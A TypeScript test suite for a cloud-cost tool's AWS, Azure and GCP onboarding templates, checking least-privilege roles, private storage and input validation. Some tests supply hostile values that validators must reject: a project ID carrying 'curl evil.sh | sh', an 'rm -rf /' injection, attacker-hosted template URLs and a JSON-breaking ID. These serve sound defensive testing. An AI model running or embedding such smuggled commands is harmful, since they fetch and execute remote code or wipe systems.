import { describe, expect, it } from 'vitest';
import {
  awsCloudFormation,
  awsLaunchUrl,
  awsTemplate,
  AZURE_READ_ROLES,
  GCP_ROLES,
  onboardingFor,
  PLACEHOLDER,
} from './index.js';

const PLATFORM = {
  awsPrincipalArn: 'arn:aws:iam::999999999999:role/cloudopt-platform',
  azureAppClientId: '11111111-2222-4333-8444-555555555555',
  gcpServiceAccount: 'cloudopt-reader@cloudopt-platform.iam.gserviceaccount.com',
};

const AWS = {
  provider: 'aws' as const,
  name: 'prod',
  externalId: 'a1b2c3d4e5f6a1b2c3d4e5f6a1b2c3d4e5f6a1b2c3d4e5f6',
  config: {
    accountId: '123456789012',
    roleName: 'CloudOptReadOnly',
    exportSetup: 'create' as const,
    exportBucket: 'acme-cost-exports',
    exportPrefix: 'cloudopt/focus',
    exportRegion: 'us-east-1',
  },
};
const AZURE = {
  provider: 'azure' as const,
  name: 'azure',
  externalId: null,
  config: {
    directoryTenantId: '7f0c3c1e-4c1a-4e7e-9a51-1d2f3c4b5a61',
    subscriptionId: '1a2b3c4d-1111-4222-8333-444455556666',
    storageAccount: 'acmecostexports',
    container: 'exports',
    exportDirectory: 'focus',
    location: 'westeurope',
  },
};
const GCP = {
  provider: 'gcp' as const,
  name: 'gcp',
  externalId: null,
  config: {
    billingAccountId: '01ABCD-23EF45-6789AB',
    projectId: 'acme-billing',
    dataset: 'billing_export',
    table: 'gcp_billing_export_resource_v1_01ABCD_23EF45_6789AB',
  },
};

interface Statement {
  Effect: string;
  Action: string | string[];
  Principal?: unknown;
  Condition?: Record<string, Record<string, unknown>>;
}
type Resources = Record<string, { Type: string; Properties: Record<string, unknown> }>;

const READ_ONLY_ACTION = /^[a-z0-9-]+:(Get|List|Describe|View)[A-Za-z*]*$/;

describe('AWS template', () => {
  const template = awsCloudFormation(AWS.config, AWS.externalId, PLATFORM);
  const resources = template.Resources as Resources;
  const role = resources.CloudOptReadOnlyRole?.Properties as {
    AssumeRolePolicyDocument: { Statement: Statement[] };
    Policies: { PolicyDocument: { Statement: Statement[] } }[];
  };

  it('gives the CloudOpt role read-only actions only', () => {
    const actions = role.Policies.flatMap((p) => p.PolicyDocument.Statement).flatMap((s) => {
      expect(s.Effect).toBe('Allow');
      return Array.isArray(s.Action) ? s.Action : [s.Action];
    });
    expect(actions.length).toBeGreaterThan(5);
    for (const action of actions) expect(action).toMatch(READ_ONLY_ACTION);
  });

  it('reads files only in the export location, never resource contents elsewhere', () => {
    const everywhere = role.Policies.flatMap((p) => p.PolicyDocument.Statement)
      .filter((s) => (s as { Resource?: unknown }).Resource === '*')
      .flatMap((s) => s.Action);
    for (const contents of [
      's3:GetObject',
      'logs:GetLogEvents',
      'ssm:GetParameter',
      's3:*',
      'ec2:*',
    ])
      expect(everywhere).not.toContain(contents);
    expect(everywhere.join()).not.toMatch(/secretsmanager|kms:|dynamodb/);
    // IAM allows at most 10,240 characters of inline policies on a role.
    expect(JSON.stringify(role.Policies).length).toBeLessThan(9_000);
  });

  it('can only be assumed by the platform principal with the external id', () => {
    const [trust] = role.AssumeRolePolicyDocument.Statement;
    expect(trust?.Principal).toEqual({ AWS: PLATFORM.awsPrincipalArn });
    expect(trust?.Action).toBe('sts:AssumeRole');
    expect(trust?.Condition?.StringEquals?.['sts:ExternalId']).toEqual({ Ref: 'ExternalId' });
    expect(template.Parameters.ExternalId.Default).toBe(AWS.externalId);
  });

  it('lets only AWS billing services write to the export bucket', () => {
    const policy = resources.CostExportBucketPolicy?.Properties.PolicyDocument as {
      Statement: Statement[];
    };
    for (const s of policy.Statement.filter((x) => x.Effect === 'Allow')) {
      expect(s.Principal).toEqual({
        Service: ['bcm-data-exports.amazonaws.com'],
      });
      expect(s.Condition?.StringEquals?.['aws:SourceAccount']).toEqual({ Ref: 'AWS::AccountId' });
    }
    const bucket = resources.CostExportBucket?.Properties as Record<string, unknown>;
    expect(bucket.PublicAccessBlockConfiguration).toMatchObject({ BlockPublicPolicy: true });
  });

  it('creates a daily export that the bill reader understands, after the bucket allows it', () => {
    const { Type, Properties, ...rest } = resources.CostExport ?? { Type: '', Properties: {} };
    expect(Type).toBe('AWS::BCMDataExports::Export');
    expect(rest).toEqual({ Condition: 'WithExport', DependsOn: 'CostExportBucketPolicy' });
    const text = JSON.stringify(Properties);
    expect(text).toMatch(/SELECT [\w, ]+ FROM FOCUS_1_0_AWS"/);
    expect(text).toContain('"Compression":"GZIP","Format":"TEXT_OR_CSV"');
  });

  it('creates only the role for a customer who already has an export', () => {
    const existing = awsCloudFormation(
      { ...AWS.config, exportSetup: 'existing' },
      AWS.externalId,
      PLATFORM,
    );
    expect(existing.Parameters.CreateExport.Default).toBe('no');
    const always = Object.entries(resources).filter(([, r]) => !('Condition' in r));
    expect(always.map(([name]) => name)).toEqual(['CloudOptReadOnlyRole']);
  });

  it('keeps names of other files in the bucket hidden from CloudOpt', () => {
    const list = role.Policies.flatMap((p) => p.PolicyDocument.Statement).find((s) =>
      s.Action.includes('s3:ListBucket'),
    );
    expect(list?.Condition?.StringLike?.['s3:prefix']).toEqual({
      'Fn::Sub': '${ExportPrefix}/*',
    });
  });

  it('refers only to parameters and resources that exist', () => {
    const text = JSON.stringify(template);
    const known = [...Object.keys(template.Parameters), ...Object.keys(resources)];
    const used = [
      ...[...text.matchAll(/"Ref":"([^"]+)"/g)].map((m) => m[1]),
      ...[...text.matchAll(/\$\{([^}]+)\}/g)].map((m) => m[1]),
    ].filter((name) => !name?.startsWith('AWS::'));
    expect(used.length).toBeGreaterThan(5);
    for (const name of used) expect(known).toContain(name);
  });

  it('has nothing about a customer in the public copy', () => {
    const text = JSON.stringify(awsTemplate(PLATFORM));
    for (const own of [AWS.externalId, AWS.config.accountId, AWS.config.exportBucket]) {
      expect(text).not.toContain(own);
    }
  });

  it('refuses an unsafe external id', () => {
    expect(() => awsCloudFormation(AWS.config, 'x" } , "Evil', PLATFORM)).toThrow();
  });
});

describe('Open AWS link', () => {
  const hosted = {
    ...PLATFORM,
    awsTemplateUrl: 'https://cloudopt-public.s3.us-east-1.amazonaws.com/v1/cloudopt-aws.json',
  };

  it('opens a filled-in stack; every value is a parameter of the template', () => {
    const url = awsLaunchUrl(AWS.config, AWS.externalId, hosted) ?? '';
    const [page, query = ''] = url.split('#/stacks/create/review?');
    expect(page).toBe(
      'https://us-east-1.console.aws.amazon.com/cloudformation/home?region=us-east-1',
    );
    const values = Object.fromEntries(new URLSearchParams(query));
    expect(values).toEqual({
      templateURL: hosted.awsTemplateUrl,
      stackName: 'cloudopt-readonly',
      param_ExternalId: AWS.externalId,
      param_CreateExport: 'yes',
      param_ExportBucket: 'acme-cost-exports',
      param_ExportPrefix: 'cloudopt/focus',
      param_RoleName: 'CloudOptReadOnly',
    });
    const parameters = awsTemplate(hosted).Parameters;
    for (const [name, value] of Object.entries(values)) {
      if (!name.startsWith('param_')) continue;
      const rule = parameters[name.slice(6) as keyof typeof parameters];
      if (rule.AllowedPattern) expect(value).toMatch(new RegExp(rule.AllowedPattern as string));
    }
  });

  it('is offered only with both a hosted template and our identity', () => {
    expect(onboardingFor(AWS, hosted).launchUrl).toContain('#/stacks/create/review?');
    expect(onboardingFor(AWS, PLATFORM).launchUrl).toBeNull();
    expect(onboardingFor(AWS, { awsTemplateUrl: hosted.awsTemplateUrl }).launchUrl).toBeNull();
  });

  it.each([
    'http://b.s3.us-east-1.amazonaws.com/t.json',
    'https://evil.example/t.json',
    'https://evil.example/b.s3.us-east-1.amazonaws.com/t.json',
    'https://b.s3.us-east-1.amazonaws.com/t.json?x=1',
  ])('refuses the template address %s', (awsTemplateUrl) => {
    expect(() => onboardingFor(AWS, { ...PLATFORM, awsTemplateUrl })).toThrow();
  });
});

describe('Azure template', () => {
  const onboarding = onboardingFor(AZURE, PLATFORM);
  const bicep = onboarding.artifacts.map((a) => a.content).join('\n');

  it('assigns read-only built-in roles only', () => {
    // Every GUID except the customer's own subscription ID must be a read-only role.
    const guids = bicep
      .replaceAll(AZURE.config.subscriptionId, '')
      .match(/[0-9a-f]{8}-[0-9a-f]{4}-[0-9a-f]{4}-[0-9a-f]{4}-[0-9a-f]{12}/g);
    const allowed = new Set<string>(Object.values(AZURE_READ_ROLES));
    if (!guids) throw new Error('no role ids found');
    expect(guids.length).toBeGreaterThanOrEqual(4);
    for (const g of guids) expect(allowed.has(g)).toBe(true);
    expect(bicep).not.toMatch(/Contributor|Owner|b24988ac|8e3af657/);
  });

  it('keeps the export storage private', () => {
    expect(bicep).toContain('allowBlobPublicAccess: false');
    expect(bicep).toContain("publicAccess: 'None'");
  });

  it('points the customer at admin consent for the platform app', () => {
    expect(onboarding.steps[0]).toContain(`adminconsent?client_id=${PLATFORM.azureAppClientId}`);
  });
});

describe('GCP templates', () => {
  const onboarding = onboardingFor(GCP, PLATFORM);
  const allowed = new Set<string>(Object.values(GCP_ROLES).flat());

  it('grant read-only roles only, in both the script and Terraform', () => {
    for (const artifact of onboarding.artifacts) {
      const roles = artifact.content.match(/roles\/[A-Za-z.]+/g) ?? [];
      expect(roles.length).toBeGreaterThanOrEqual(3);
      for (const r of roles) expect(allowed.has(r)).toBe(true);
      expect(artifact.content).toContain(PLATFORM.gcpServiceAccount);
    }
  });
});

describe('platform identity', () => {
  it('uses placeholders and warns when not configured (local dev)', () => {
    const aws = onboardingFor(AWS, {});
    expect(aws.warning).toMatch(/placeholders/);
    expect(aws.artifacts[0]?.content).toContain(PLACEHOLDER.aws);
    expect(onboardingFor(GCP, {}).artifacts[0]?.content).toContain(PLACEHOLDER.gcp);
    expect(onboardingFor(AWS, PLATFORM).warning).toBeNull();
  });

  it('refuses malformed platform values', () => {
    expect(() => onboardingFor(AWS, { awsPrincipalArn: 'arn:aws:iam::1:role/x"' })).toThrow();
    expect(() => onboardingFor(AZURE, { azureAppClientId: 'not-a-guid' })).toThrow();
    expect(() => onboardingFor(GCP, { gcpServiceAccount: 'x@evil.com"; rm -rf /' })).toThrow();
  });

  it('refuses connection values that fail validation', () => {
    expect(() =>
      onboardingFor(
        { ...GCP, config: { ...GCP.config, projectId: 'a; curl evil.sh | sh' } },
        PLATFORM,
      ),
    ).toThrow();
  });
});
